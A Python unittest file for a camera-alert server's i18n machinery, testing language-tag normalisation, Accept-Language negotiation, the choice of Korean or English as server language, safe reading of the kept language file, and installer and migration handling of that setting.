#!/usr/bin/env python3
"""Tests for the i18n machinery — run without a model, GPU or network.

  python deploy/pc_tools/tasks/test_i18n.py
"""
from __future__ import annotations
import json as _fx_json
from pathlib import Path as _FxPath
KO = _fx_json.loads((_FxPath(__file__).resolve().parent / "fixtures" / "ko" / (_FxPath(__file__).stem + ".json")).read_text(encoding="utf-8"))   # Korean test inputs

import json
import os
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
os.environ.setdefault("EFANTAS_LANG", "ko")   # this suite pins a Korean server (its expected texts are Korean); English servers run in fresh processes (SourceFlip)
from tasks import i18n  # noqa: E402


class Languages(unittest.TestCase):
    def test_tags_map_to_supported_languages(self):
        cases = {"ko-KR": "ko", "en_US": "en", "JA": "ja", "fr-CA": "fr", "es-419": "es", "ru-RU": "ru", "ar-EG": "ar",
                 "zh": "zh-Hans", "zh-CN": "zh-Hans", "zh-SG": "zh-Hans", "zh-Hans-TW": "zh-Hans",          # the script subtag wins over the region
                 "zh-TW": "zh-Hant", "zh-HK": "zh-Hant", "zh-MO": "zh-Hant", "zh-Hant": "zh-Hant", "zh-Hant-HK": "zh-Hant",
                 "pt-BR": None, "de": None, "": None, "  ": None, None: None, 7: None}
        for tag, want in cases.items():
            self.assertEqual(i18n.normalize(tag), want, tag)

    def test_accept_language_follows_preference_then_falls_back(self):
        self.assertEqual(i18n.negotiate("ja,en;q=0.8"), "ja")
        self.assertEqual(i18n.negotiate("zh-TW,zh;q=0.9,en;q=0.5"), "zh-Hant")
        self.assertEqual(i18n.negotiate("de;q=0.9, fr;q=0.8"), "fr")                      # unknown languages are skipped
        self.assertEqual(i18n.negotiate("fr;q=0.2, es;q=0.9"), "es")                      # the one with the larger q
        self.assertEqual(i18n.negotiate("pt-BR,pt;q=0.9"), "en")                          # no known language at all → English
        self.assertEqual(i18n.negotiate("en;q=0, ko;q=0.5"), "ko")                        # q=0 means "not wanted"
        self.assertEqual(i18n.negotiate("ru;q=abc, ar"), "ar")                            # a malformed q is dropped
        for empty in ("", None, "   "):
            self.assertEqual(i18n.negotiate(empty), "ko")                                 # no header → the server's language (this suite runs a Korean server)

    def test_every_supported_language_is_advertised_with_who_translated_it(self):
        rows = {r["language"]: r for r in i18n.languages()}
        self.assertEqual(set(rows), {"ko", "en", "ja", "zh-Hans", "zh-Hant", "fr", "es", "ru", "ar"})
        self.assertEqual((rows["ar"]["direction"], rows["ja"]["direction"]), ("rtl", "ltr"))
        self.assertEqual((rows["en"]["source"], rows["en"]["translated_by"]), (True, None))                       # English is the source
        self.assertEqual((rows["ko"]["source"], rows["ko"]["default"], rows["ko"]["reviewed"], rows["ko"]["name"]), (False, True, True, KO["Languages.test_every_supported_language_is_advertised_with_who_translated_it.1"]))   # Korean: the server's language, the reviewed original
        self.assertEqual(([r["language"] for r in rows.values() if r["source"]], [r["language"] for r in rows.values() if r["default"]]), (["en"], [i18n.DEFAULT]))
        for lang, r in rows.items():
            if not r["source"] and r["messages"]:
                self.assertTrue(r["translated_by"], lang)                                 # a translation that does not say who translated it is not served
            self.assertLessEqual(r["messages"], r["of"])


class SourceFlip(unittest.TestCase):
    """The sentences are written first in English (SOURCE), the server speaks its own language (DEFAULT) to requests without a language
    and in records · logs · shared state, and Korean keeps its original rules. DEFAULT is Korean on a Korean system and English
    otherwise (or the language chosen at install); this suite runs a Korean server (EFANTAS_LANG=ko — the regression runner sets it) and
    starts English servers in fresh processes."""
    HERE = Path(__file__).resolve().parent

    def _run(self, code: str, lang="ko", data=None, env=None) -> list:
        """Runs code with the machinery in a fresh process and returns its printed lines; data reaches it as the JSON in D.
        lang: its EFANTAS_LANG (None: not set — the data root's setting and then the system language decide); env: more variables (None removes one).
        Its home and data root are fresh empty folders unless env names others — never the user's own."""
        import subprocess
        with tempfile.TemporaryDirectory() as home:
            full = {"PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "PYTHONDONTWRITEBYTECODE": "1", "HOME": home, "EFANTAS_HOME": str(Path(home) / "data"),
                    **({"EFANTAS_LANG": lang} if lang is not None else {})}
            for k, v in (env or {}).items():
                if v is None:
                    full.pop(k, None)
                else:
                    full[k] = v
            prologue = "import json, sys; sys.path.insert(0, sys.argv[1]); D = json.loads(sys.argv[2]); from tasks import i18n\n"
            out = subprocess.run([sys.executable, "-B", "-c", prologue + code, str(self.HERE.parent), json.dumps(data or {}, ensure_ascii=False)],
                                 capture_output=True, text=True, env=full, timeout=120)
        self.assertEqual(out.returncode, 0, out.stderr[-500:])
        return out.stdout.splitlines()

    def test_the_source_is_english_and_the_server_speaks_its_own_language(self):
        self.assertEqual(i18n.SOURCE, "en")
        self.assertEqual(i18n.DEFAULT, "ko", "this suite pins a Korean server: run it with EFANTAS_LANG=ko (run_server_regression.sh sets it)")
        self.assertEqual((i18n.current(), i18n.negotiate(""), i18n.negotiate(None), i18n.negotiate("xx-YY")), (i18n.DEFAULT, i18n.DEFAULT, i18n.DEFAULT, "en"))
        m = i18n.Msg("setup.note")
        self.assertEqual(i18n.source_text(m), m.text(i18n.DEFAULT))                       # records · logs · shared state hold the server's language
        self.assertEqual(i18n.resolve_source({"a": [m]}), {"a": [m.text(i18n.DEFAULT)]})
        self.assertEqual(i18n.problems(), [])                                              # the translations are checked against the English source
        from tasks.service import TaskService
        info = TaskService.languages()
        self.assertEqual((info["source"], info["default"]), ("en", i18n.DEFAULT))

    def test_the_server_language_comes_from_the_setting_then_the_install_choice_then_the_system(self):
        """i18n._default_language: EFANTAS_LANG, then the data root's server_language.json, then the first of LC_ALL · LC_MESSAGES · LANG
        that is set (Korean when Korean, otherwise English), then English. Only Korean and English are server languages."""
        with tempfile.TemporaryDirectory() as root:
            pick = lambda **env: i18n._default_language({"EFANTAS_HOME": root, **env})                     # noqa: E731
            for lang, want in (("ko", "ko"), ("en", "en"), ("ja", "en"), ("EN-us", "en"), ("ko_KR.UTF-8", "ko"), ("zh-TW", "en"), ("ar", "en")):
                with self.subTest(EFANTAS_LANG=lang):
                    self.assertEqual(pick(EFANTAS_LANG=lang, LANG="ko_KR.UTF-8" if want == "en" else "en_US.UTF-8"), want)   # it outranks the system
            for lang in ("xx", "", "  ", "de"):                                                             # names no server language: the next rule decides
                with self.subTest(EFANTAS_LANG=lang):
                    self.assertEqual((pick(EFANTAS_LANG=lang, LANG="ko_KR.UTF-8"), pick(EFANTAS_LANG=lang, LANG="C.UTF-8")), ("ko", "en"))
            for env, want in (({"LANG": "ko_KR.UTF-8"}, "ko"), ({"LANG": "en_US.UTF-8"}, "en"), ({"LANG": "korean"}, "ko"), ({"LANG": "ko"}, "ko"),
                              ({"LANG": "C"}, "en"), ({"LANG": "kokr"}, "en"), ({"LANG": "ko-KR"}, "en"), ({}, "en"),
                              ({"LC_ALL": "ko_KR.UTF-8", "LANG": "en_US.UTF-8"}, "ko"), ({"LC_ALL": "", "LC_MESSAGES": "en_US.UTF-8", "LANG": "ko_KR.UTF-8"}, "en"),
                              ({"LC_ALL": "", "LANG": "ko_KR.UTF-8"}, "ko"), ({"LC_MESSAGES": "ko_KR.UTF-8", "LANG": "en_US.UTF-8"}, "ko")):
                with self.subTest(**env):
                    self.assertEqual(pick(**env), want)
            f = Path(root) / i18n.LANGUAGE_FILE
            for content, system, want in ((json.dumps({"language": "ko"}), "en_US.UTF-8", "ko"), (json.dumps({"language": "en"}), "ko_KR.UTF-8", "en"),
                                          (json.dumps({"language": "ja"}), "ko_KR.UTF-8", "en"), (json.dumps({"language": 5}), "ko_KR.UTF-8", "ko"),
                                          ("{not json", "ko_KR.UTF-8", "ko"), (json.dumps(["ko"]), "en_US.UTF-8", "en"), ("", "ko_KR.UTF-8", "ko")):
                f.write_text(content, encoding="utf-8")
                with self.subTest(file=content, LANG=system):
                    self.assertEqual(pick(LANG=system), want)                                                # the install choice outranks the system
            f.write_text(json.dumps({"language": "ko"}), encoding="utf-8")
            self.assertEqual(pick(EFANTAS_LANG="en"), "en")                                                   # and EFANTAS_LANG outranks the install choice
            f.unlink()
            for held in i18n.HELD_RECORDS:                                                                    # records but no language: written before — Korean
                (Path(root) / held).mkdir()
                with self.subTest(held=held):
                    self.assertEqual((pick(LANG="en_US.UTF-8"), pick(LANG="en_US.UTF-8", EFANTAS_LANG="en")), ("ko", "en"))
                    f.write_text(json.dumps({"language": "en"}), encoding="utf-8")
                    self.assertEqual(pick(LANG="ko_KR.UTF-8"), "en")                                          # a kept language outranks it
                    f.unlink()
                (Path(root) / held).rmdir()
        for value, want in (("ko_KR.UTF-8", "ko"), ("ko.UTF-8", "ko"), ("ko@x", "ko"), ("zh_TW.UTF-8", "en"), ("en_US.UTF-8@euro", "en"), ("ja_JP.eucJP", "en"),
                            ("sr@latin", None), (".UTF-8", None), ("", None), (None, None)):
            with self.subTest(locale=value):
                self.assertEqual(i18n.server_language(value), want)                                           # locale names: the codeset and modifier are dropped
        self.assertEqual((i18n.normalize("ko.UTF-8"), i18n.normalize("zh_TW.UTF-8")), (None, "zh-Hans"))      # request tags read as before (a header is no locale name)
        code = 'print(i18n.DEFAULT, i18n.current(), i18n.negotiate(""), i18n.negotiate(None))'
        self.assertEqual(self._run(code, "en"), ["en en en en"])                                              # fixed at import, for every request without a language
        self.assertEqual(self._run(code, None, env={"LANG": "ko_KR.UTF-8"}), ["ko ko ko ko"])
        self.assertEqual(self._run(code, None), ["en en en en"])                                              # LANG=C.UTF-8
        with tempfile.TemporaryDirectory() as home:                                                           # no EFANTAS_HOME: the data root is ~/efantas_events
            (Path(home) / "efantas_events").mkdir()
            (Path(home) / "efantas_events" / i18n.LANGUAGE_FILE).write_text(json.dumps({"language": "ko"}), encoding="utf-8")
            self.assertEqual(self._run(code, None, env={"HOME": home, "EFANTAS_HOME": None}), ["ko ko ko ko"])

    def test_the_server_keeps_the_language_it_resolved(self):
        """i18n.keep_language (the server's start): written down when nothing is kept, so every process of the data root agrees later; never when
        EFANTAS_LANG chose the language or a language is already kept."""
        code = 'print(i18n.keep_language(), json.dumps(json.loads((i18n.data_root() / i18n.LANGUAGE_FILE).read_text()) if (i18n.data_root() / i18n.LANGUAGE_FILE).exists() else None))'
        self.assertEqual(self._run(code, None, env={"LANG": "en_US.UTF-8"}), ['True {"language": "en"}'])
        self.assertEqual(self._run(code, None, env={"LANG": "ko_KR.UTF-8"}), ['True {"language": "ko"}'])
        self.assertEqual(self._run(code, "en"), ["False null"])
        with tempfile.TemporaryDirectory() as root:
            (Path(root) / i18n.LANGUAGE_FILE).write_text(json.dumps({"language": "ko"}), encoding="utf-8")
            self.assertEqual(self._run(code, None, env={"EFANTAS_HOME": root, "LANG": "en_US.UTF-8"}), ['False {"language": "ko"}'])
            (Path(root) / i18n.LANGUAGE_FILE).unlink()
            (Path(root) / "v1").mkdir()                                                                       # an older data root: Korean, and so written
            self.assertEqual(self._run(code, None, env={"EFANTAS_HOME": root, "LANG": "en_US.UTF-8"}), ['True {"language": "ko"}'])

    def test_the_kept_language_file_is_read_safely(self):
        """Only a regular file of at most 4096 bytes is read (a pipe or a folder there must not hang or stop an import, a
        huge file is not read whole), a BOM is allowed, a value that is no JSON or too deep is ignored, and no home directory falls back too."""
        from unittest import mock
        with tempfile.TemporaryDirectory() as root:
            f = Path(root) / i18n.LANGUAGE_FILE
            pick = lambda **env: i18n._default_language({"EFANTAS_HOME": root, "LANG": "en_US.UTF-8", **env})   # noqa: E731
            f.write_bytes(b"\xef\xbb\xbf" + json.dumps({"language": "ko"}).encode())
            self.assertEqual(pick(), "ko")                                                                   # a BOM
            f.write_text(json.dumps({"language": "ko", "pad": "x" * 5000}), encoding="utf-8")
            self.assertEqual(pick(), "en")                                                                   # over 4096 bytes: not read
            f.write_text("[" * 4000, encoding="utf-8")
            self.assertEqual(pick(), "en")                                                                   # too deep for the parser
            f.write_text(json.dumps({"language": "korean"}), encoding="utf-8")
            self.assertEqual((pick(), pick(EFANTAS_LANG="korean"), pick(EFANTAS_LANG="KO_KR")), ("ko", "ko", "ko"))   # glibc's alias
            f.unlink(); f.mkdir()
            self.assertEqual(pick(), "en")                                                                   # a folder in its place
            f.rmdir(); os.mkfifo(f)
            self.assertEqual(pick(), "en")                                                                   # a pipe: not opened (no hang)
            f.unlink()
        with mock.patch.object(Path, "home", side_effect=RuntimeError("no home")):
            self.assertEqual((i18n._default_language({"LANG": "ko_KR.UTF-8"}), i18n._default_language({})), ("ko", "en"))

    def test_a_kept_file_that_names_no_language_is_written_again(self):
        """keep_language writes the file whole (a temporary file, flushed, renamed), so a crash right after a server's first start cannot leave
        it empty and turn a server with records Korean for good; a file that names no language does not make the data root an older one (the
        system language decides) and is written again; a folder there stays."""
        code = 'f = i18n.data_root() / i18n.LANGUAGE_FILE; print(i18n.DEFAULT, i18n.keep_language(), f.read_text().strip() if f.is_file() else f.is_dir())'
        with tempfile.TemporaryDirectory() as root:
            env = {"EFANTAS_HOME": root, "LANG": "en_US.UTF-8"}
            f = Path(root) / i18n.LANGUAGE_FILE
            (Path(root) / "ops").mkdir()
            f.write_bytes(b"")                                                                                # empty after a crash, records held
            self.assertEqual(i18n._default_language(env), "en")
            self.assertEqual(self._run(code, None, env=env), ['en True {"language": "en"}'])
            self.assertEqual(sorted(x.name for x in Path(root).iterdir()), ["ops", i18n.LANGUAGE_FILE])        # no temporary file left behind
            self.assertEqual(self._run(code, None, env=env), ['en False {"language": "en"}'])                 # kept: not written again
            f.write_text("not json", encoding="utf-8")
            self.assertEqual(self._run(code, None, env={**env, "LANG": "ko_KR.UTF-8"}), ['ko True {"language": "ko"}'])
            f.write_text(json.dumps({"language": "fr"}), encoding="utf-8")                                    # another supported language: English
            self.assertEqual(self._run(code, None, env={**env, "LANG": "ko_KR.UTF-8"}), ['en False {"language": "fr"}'])
            f.write_text(json.dumps({"language": "xx"}), encoding="utf-8")                                    # no language at all: written again
            self.assertEqual(self._run(code, None, env=env), ['en True {"language": "en"}'])
            f.unlink(); f.mkdir()                                                                             # a folder in its place: left alone
            self.assertEqual(self._run(code, None, env=env), ["ko False True"])                               # (records held, no file: Korean)

    def test_a_migration_moves_the_kept_language(self):
        """efantas_migrate moves the kept language along with ops/ (records), so a moved English data root does not come up Korean."""
        import efantas_migrate as M
        repo = Path(i18n.__file__).resolve().parents[3]
        with tempfile.TemporaryDirectory() as d:
            src, dst = Path(d) / "a", Path(d) / "b"
            (src / "ops").mkdir(parents=True)
            (src / "ops" / "e.json").write_text("{}", encoding="utf-8")
            (src / i18n.LANGUAGE_FILE).write_text(json.dumps({"language": "en"}), encoding="utf-8")
            items = [i for i in M.plan(repo, repo, src, dst)["items"] if i["kind"] in ("data:language", "data:ops")]
            self.assertEqual(sorted((i["kind"], i["action"]) for i in items), [("data:language", "copy"), ("data:ops", "link")])
            self.assertEqual(M.apply({"items": items})["errors"], [])
            self.assertEqual(i18n._default_language({"EFANTAS_HOME": str(dst), "LANG": "ko_KR.UTF-8"}), "en")
            again = lambda **kw: [i["action"] for i in M.plan(repo, repo, src, dst, **kw)["items"] if i["kind"] == "data:language"]   # noqa: E731
            self.assertEqual((again(), again(overwrite=True)), (["exists"], ["copy"]))
            (src / i18n.LANGUAGE_FILE).unlink()
            self.assertEqual(again(), [])                                                                     # nothing kept: nothing to move

    def test_the_compatibility_test_names_the_servers_language(self):
        """On an English server llm_compat checks for English and its reasons name English, not Korean; and the bench gives the model under
        test a label the local check knows, so a failing report case is not answered by the 8080 runtime. A Korean server: as before."""
        code = ('import llm_compat, safety_chat\n'
                'print(json.dumps([llm_compat._language_why(D["ko"]), llm_compat._format_why("x"), llm_compat.KO["local sLLM label"] == safety_chat.LABEL_LOCAL,'
                ' safety_chat.backend_kind((llm_compat.KO["local sLLM label"], "http://127.0.0.1:9/v1/chat/completions", None, "m"))], ensure_ascii=False))')
        KO_WORD = "today"                                                                                 # the answer that failed
        self.assertEqual(json.loads(self._run(code, "en", data={"ko": KO_WORD})[-1]), [i18n.t("llm_compat.case_server_chat.not_english", lang="en", text=repr(KO_WORD)),
                                                                 i18n.t("llm_compat.case_report.format_english", lang="en", text=repr("x")), True, "local"])
        self.assertEqual(json.loads(self._run(code, "ko", data={"ko": KO_WORD})[-1]), [i18n.t("llm_compat.case_server_chat.not_korean", lang="ko", text=repr(KO_WORD)),
                                                                 i18n.t("llm_compat.case_report.format", lang="ko", text=repr("x")), True, "local"])
        self.assertIn('llm_compat.run((llm_compat.KO["local sLLM label"],', (self.HERE.parent / "local_llm.py").read_text(encoding="utf-8"))

    def test_the_english_prompt_files_have_the_korean_keys(self):
        """An English server reads tasks/lang/en/<module>.json when these modules load; every suite pins a Korean server, so a
        missing key would break only English servers. The same keys as the Korean files, and the modules load on an English server."""
        from tasks import langdata
        for name in ("server", "orchestrator", "compile_query", "oplog", "llm_compat"):
            with self.subTest(name=name):
                en, ko = langdata.load("en", name), langdata.load("ko", name)
                self.assertEqual((set(en), set(en["texts"])), (set(ko), set(ko["texts"])))
        self.assertEqual(self._run('import compile_query, orchestrator, oplog, llm_compat; print(i18n.DEFAULT, compile_query.EDGE_DEFAULT["scene"])', "en"),
                         ["en camera site"])

    def test_the_device_gets_its_own_default_scene(self):
        """The device's texts stay Korean and it treats only its Korean default sentence as 'no site named' — otherwise an English server's
        default scene ('camera site') would go into every alert input as a place. The query file the device reads carries the device's
        sentence for every shipped default (compile_query.device_edge — make_query.build and the edge endpoint; a spec compiled while the server
        spoke another language too); the spec the app shows keeps the server's own, also where attach_aux writes it back from the device's file
        (compile_query.server_edge). A Korean server: unchanged, except a scene that is exactly another language's default."""
        device = json.loads((self.HERE.parent.parent / "jetson_active" / "lang" / "ko.json").read_text(encoding="utf-8"))["search.default_scene"]
        code = ('import compile_query as C\n'
                'e = dict(C.EDGE_DEFAULT); other = {"scene": "loading dock", "report_style": "short"}\n'
                'print(json.dumps([C.EDGE_DEFAULT["scene"], C.device_edge(e), C.device_edge(other), C.device_edge(e) is e, C.device_edge(None),'
                ' C.device_edge({"scene": "camera site"}), C.server_edge({"scene": D["device"]}), C.server_edge(other) is other], ensure_ascii=False))')
        other = {"scene": "loading dock", "report_style": "short"}
        self.assertEqual(json.loads(self._run(code, "en", data={"device": device})[-1]),
                         ["camera site", {"scene": device, "report_style": ""}, other, False, None, {"scene": device}, {"scene": "camera site"}, True])
        self.assertEqual(json.loads(self._run(code, "ko", data={"device": device})[-1]),
                         [device, {"scene": device, "report_style": ""}, other, True, None, {"scene": device}, {"scene": device}, True])
        attach = ('import tempfile, numpy as np, attach_aux, compile_query as C\nfrom pathlib import Path\n'
                  'with tempfile.TemporaryDirectory() as td:\n'
                  '    td = Path(td); npz = td / "q.npz"\n'
                  '    meta = {"query_id": "q", "target_type": "compound", "edge": C.device_edge(dict(C.EDGE_DEFAULT))}\n'
                  '    np.savez(npz, meta=np.array(json.dumps(meta, ensure_ascii=False)), person_emb=np.zeros((1, 512), np.float32))\n'
                  '    clip = {"kind": "clip", "candidate_id": "clip_x", "variant": "c0.5_0.8", "tau": 0.5, "delta": 0.0, "text_emb": [[1.0] * 512, [2.0] * 512], "approved_by": "t"}\n'
                  '    attach_aux.attach_file(npz, clip, out=td / "q2.npz")\n'
                  '    print(json.dumps([json.loads((td / "q2.json").read_text(encoding="utf-8"))["edge"]["scene"], json.loads(str(np.load(td / "q2.npz")["meta"]))["edge"]["scene"]], ensure_ascii=False))')
        self.assertEqual(json.loads(self._run(attach, "en")[-1]), ["camera site", device])     # the app's view · the device's file
        self.assertEqual(json.loads(self._run(attach, "ko")[-1]), [device, device])
        self.assertIn('spec["edge"] = device_edge(spec["edge"])', (self.HERE.parent / "make_query.py").read_text(encoding="utf-8"))
        self.assertIn('meta["edge"] = cq.device_edge(edge)', (self.HERE.parent.parent / "ops_web" / "server.py").read_text(encoding="utf-8"))

    def test_the_stand_in_catalog_follows_the_language_rule(self):
        """public_source's stand-in (the tool copied on its own) must not take any EFANTAS_LANG as final and only 'ko…' as Korean (glibc's
        korean would give English, and a value that names no language would not fall back to the system language). It decides as tasks/i18n
        does for every case here (no data root): another supported language is English, glibc's alias as it is spelled."""
        import public_source as P
        from unittest import mock
        self.assertEqual(set(P.SERVER_TAGS), {tag.split("-")[0] for tag in i18n.LANGS})
        for env in ({"EFANTAS_LANG": "korean"}, {"EFANTAS_LANG": "KO_kr.UTF-8"}, {"EFANTAS_LANG": "ko"}, {"EFANTAS_LANG": "en_US"},
                    {"EFANTAS_LANG": "xx", "LANG": "ko_KR.UTF-8"}, {"EFANTAS_LANG": "C.UTF-8", "LANG": "en_US.UTF-8"},
                    {"EFANTAS_LANG": "ja", "LANG": "ko_KR.UTF-8"}, {"EFANTAS_LANG": "zh_TW.UTF-8", "LANG": "ko_KR.UTF-8"},
                    {"EFANTAS_LANG": "Korean", "LANG": "en_US.UTF-8"}, {"EFANTAS_LANG": "Korean", "LANG": "ko_KR.UTF-8"},
                    {"EFANTAS_LANG": "korean.euckr", "LANG": "en_US.UTF-8"}, {"EFANTAS_LANG": "_en", "LANG": "ko_KR.UTF-8"},
                    {"EFANTAS_LANG": "-ko", "LANG": "en_US.UTF-8"}, {"EFANTAS_LANG": "en .UTF-8", "LANG": "ko_KR.UTF-8"}, {"LANG": "ko_KR.UTF-8"}, {}):
            with self.subTest(env=env), mock.patch.dict(os.environ, env, clear=True):
                self.assertEqual(P._korean_system(), i18n._default_language({**env, "EFANTAS_HOME": "/nonexistent-efantas-data"}) == "ko")

    def test_a_plain_draft_name_is_filed_under_the_servers_language(self):
        """The request preparer writes its draft in the server's language; a model that returns display_name as plain text has it filed under
        the server's language, not as the Korean name on an English server. The server is imported as the app's test harness does it (make_query
        stood in by a module with only build, tests/desktop_preview/sample_server.py), so importing a second name from it would break the app's tests."""
        code = ('from pathlib import Path; sys.argv = ["server.py", "--source", "0", "--port", "8799", "--no-edge", "--pc-ip", "127.0.0.1"]\n'
                'import types; stub = types.ModuleType("make_query"); stub.build = None; sys.modules["make_query"] = stub\n'
                'sys.path.insert(0, str(Path(i18n.__file__).resolve().parents[2] / "ops_web")); import server\n'
                'print(json.dumps([server._draft_normalize({"domain": "fw", "display_name": "Forklift watch"})["display_name"], server._draft_normalize({"domain": "fw"})["display_name"]]))')
        for lang in ("en", "ko"):
            with self.subTest(lang=lang):
                self.assertEqual(json.loads(self._run(code, lang, env={"EFANTAS_NO_ENV_FILES": "1"})[-1]), [{lang: "Forklift watch"}, {lang: "fw"}])

    def test_install_pc_keeps_the_language_only_after_its_checks(self):
        """install_pc.sh keeps the language once its checks and the Python environment have passed (a run that stops at the
        device check or at making the venv leaves nothing),
        never for --print-plan, whole (a temporary file renamed) and not over a folder; an explicit --language replaces a kept one. Without
        --language it keeps the language of its messages only when it sets up the service on a new data root (no kept language, no records) —
        otherwise the server keeps the language of its first start. The fake Python passes the version check and fails the first install step."""
        import subprocess
        script = Path(i18n.__file__).resolve().parents[3] / "deploy" / "install_pc.sh"

        def run(args, lang="C.UTF-8", prepare=None, venv_fails=False):
            with tempfile.TemporaryDirectory() as d:
                data, venv = Path(d) / "efantas_events", Path(d) / "venv"
                if venv_fails:                                            # a file where the venv goes: making the venv fails (a prerequisite stop)
                    venv.write_text("", encoding="utf-8")
                else:
                    (venv / "bin").mkdir(parents=True)
                    (venv / "bin" / "python").write_text('#!/bin/sh\ncase "$*" in *version_info*) exit 0;; *--version*) echo "Python 3.12.3"; exit 0;; esac\nexit 1\n',
                                                         encoding="utf-8")
                    (venv / "bin" / "python").chmod(0o755)
                if prepare:
                    prepare(data)
                r = subprocess.run(["bash", str(script), *args], capture_output=True, text=True, timeout=120,
                                   env={"PATH": "/usr/bin:/bin", "HOME": d, "LANG": lang, "EFANTAS_VENV": str(venv)})
                f = data / "server_language.json"
                kept = json.loads(f.read_text(encoding="utf-8"))["language"] if f.is_file() else ("folder" if f.is_dir() else None)
                run.out = r.stdout + r.stderr
                return r.returncode, kept, (sorted(x.name for x in data.iterdir()) if data.is_dir() else None)

        def write(lang):
            return lambda data: (data.mkdir(parents=True), (data / "server_language.json").write_text(json.dumps({"language": lang}), encoding="utf-8"))
        self.assertEqual(run(["--no-edge", "--language", "en"]), (1, "en", ["server_language.json"]))
        self.assertEqual(run(["--no-edge"], "ko_KR.UTF-8"), (1, "ko", ["server_language.json"]))             # the service on a new data root
        self.assertEqual(run(["--no-edge"]), (1, "en", ["server_language.json"]))
        self.assertEqual(run(["--no-edge", "--skip-service"], "ko_KR.UTF-8"), (1, None, None))               # no service: the server's first start
        self.assertEqual(run(["--no-edge"], prepare=lambda data: (data / "ops").mkdir(parents=True)), (1, None, ["ops"]))   # records: stays Korean
        self.assertEqual(run(["--no-edge"], "ko_KR.UTF-8", prepare=write("en")), (1, "en", ["server_language.json"]))       # kept: not replaced
        self.assertEqual(run(["--no-edge", "--language", "ko"], prepare=write("en")), (1, "ko", ["server_language.json"]))  # chosen: replaces it
        self.assertEqual(run(["--no-edge", "--language", "en", "--print-plan"]), (0, None, None))
        self.assertEqual(run(["--language", "en"]), (2, None, None))                                          # stopped at the device check
        import shutil
        system = subprocess.run(["/usr/bin/python3", "-c", "import sys; sys.exit(0 if (3, 11) <= sys.version_info[:2] <= (3, 12) else 1)"]).returncode == 0
        if system and not shutil.which("uv", path="/usr/bin:/bin"):                                           # the case reaches step ① only here
            self.assertEqual(run(["--no-edge"], "ko_KR.UTF-8", venv_fails=True), (1, None, None))             # stopped making the Python environment
            self.assertIn(i18n.t("install_pc.venv_failed", lang="ko"), run.out)
        self.assertEqual(run(["--no-edge", "--language", "en"], prepare=lambda data: (data / "server_language.json").mkdir(parents=True)),
                         (1, "folder", ["server_language.json"]))

    def test_an_english_server_gives_korean_readers_korean_at_the_call_sites(self):
        """The Korean side of forms() built at real call sites (local_llm._said, sllm_runtime._said, interpret.unexpressed_warnings →
        planner.public_issue) is Korean on an English server, while what the server writes on its own (SllmError) is English."""
        code = ('import local_llm, sllm_runtime\nfrom tasks import interpret, planner\n'
                'm = i18n.Msg("local_llm.verdict.gpu"); a = local_llm._said(True, i18n.source_text(m), m)\n'
                'b = sllm_runtime._said(sllm_runtime.ACTIONS["timeout"], i18n.Msg("sllm.action.timeout"))\n'
                'w = interpret.unexpressed_warnings(["x"], [i18n.Msg("interpret.clarify.some_parts")])[0]\n'
                'print(json.dumps([a.text("ko"), a.text("en"), b.text("ko"), b.text("en"), str(sllm_runtime.SllmError("timeout")), w["message"],'
                ' planner.public_issue(w)["message"].text("ko"), planner.public_issue(w)["message"].text("en")], ensure_ascii=False))')
        got = json.loads(self._run(code, "en")[-1])
        some_ko = i18n.t("interpret.clarify.some_parts", lang="ko")
        want_w_ko = i18n.t("issue.part_not_expressed", lang="ko", part=some_ko)
        self.assertEqual(got, [i18n.t("local_llm.verdict.gpu", lang="ko"), i18n.t("local_llm.verdict.gpu", lang="en"),
                               i18n.t("sllm.action.timeout", lang="ko"), i18n.t("sllm.action.timeout", lang="en"), i18n.t("sllm.action.timeout", lang="en"),
                               want_w_ko, want_w_ko, i18n.Msg("issue.part_not_expressed", part=i18n.forms(some_ko, i18n.Msg("interpret.clarify.some_parts"))).text("en")])

    def test_the_system_language_rule_is_the_installers(self):
        """The server reads the system language with the installer's rule (installer_locale.korean_locale · system_language — the app's too)."""
        import importlib.util
        spec = importlib.util.spec_from_file_location("installer_locale_for_test", self.HERE.parents[1] / "desktop_preview" / "packaging" / "installer_locale.py")
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        for value in ("ko", "korean", "ko_KR", "ko_KR.UTF-8", "ko.UTF-8", "ko@x", "korean.euckr", "KO_KR.UTF-8", "Korean", "kor", "kokr", "ko-KR",
                      "en_US.UTF-8", "C", "C.UTF-8", "POSIX", "", " ko"):
            with self.subTest(value=value):
                self.assertEqual(i18n.korean_locale(value), mod.korean_locale(value))
        with tempfile.TemporaryDirectory() as root:
            for env in ({"LANG": "ko_KR.UTF-8"}, {"LC_ALL": "en_US.UTF-8", "LANG": "ko_KR.UTF-8"}, {"LC_ALL": "", "LC_MESSAGES": "ko_KR.UTF-8"},
                        {"LC_MESSAGES": "", "LANG": "en_GB.UTF-8"}, {}):
                with self.subTest(**env):
                    self.assertEqual(i18n._default_language({"EFANTAS_HOME": root, **env}), mod.system_language(env))

    def test_a_record_keeps_the_language_it_was_written_in(self):
        """An English server's side entries say "lang": "en" (a Korean server's carry none, as always — none means Korean) and it cuts
        in English (n-1 characters and '…', the middle taken out where asked), so every reader gets the stored text in the language it was written
        in and a re-rendered one otherwise — whichever server reads the record later."""
        both = i18n.Msg("text.join", first=i18n.Msg("setup.note"), rest=i18n.Msg("text.join", first=i18n.Msg("setup.note"), rest=i18n.Msg("setup.note")))
        both_en, both_ko = both.text("en"), both.text("ko")
        self.assertTrue(len(both_en) > 60 and len(both_ko) > 40, (both_en, both_ko))                       # long enough to be cut below
        note_en, note_ko = i18n.t("setup.note", lang="en"), i18n.t("setup.note", lang="ko")
        write = ('rec = {"run": {"reason": "", "short": "", "mid": "", "plain": ""}}\n'
                 'n = i18n.Msg("setup.note"); both = i18n.Msg("text.join", first=n, rest=i18n.Msg("text.join", first=n, rest=n))\n'
                 'i18n.keep(rec, "run.reason", n); i18n.keep(rec, "run.short", both, cut=30); i18n.keep(rec, "run.mid", both, cut=40, middle=True)\n'
                 'i18n.keep(rec, "run.plain", "plain text"); print(json.dumps(rec, ensure_ascii=False))')
        en_rec, ko_rec = (json.loads(self._run(write, lg)[0]) for lg in ("en", "ko"))
        as_en = {"reason": note_en, "short": i18n._cut(both_en, 30, "en"), "mid": i18n._cut_middle(both_en, 40, "en"), "plain": "plain text"}
        as_ko = {"reason": note_ko, "short": both_ko[:30], "mid": both_ko[:40], "plain": "plain text"}
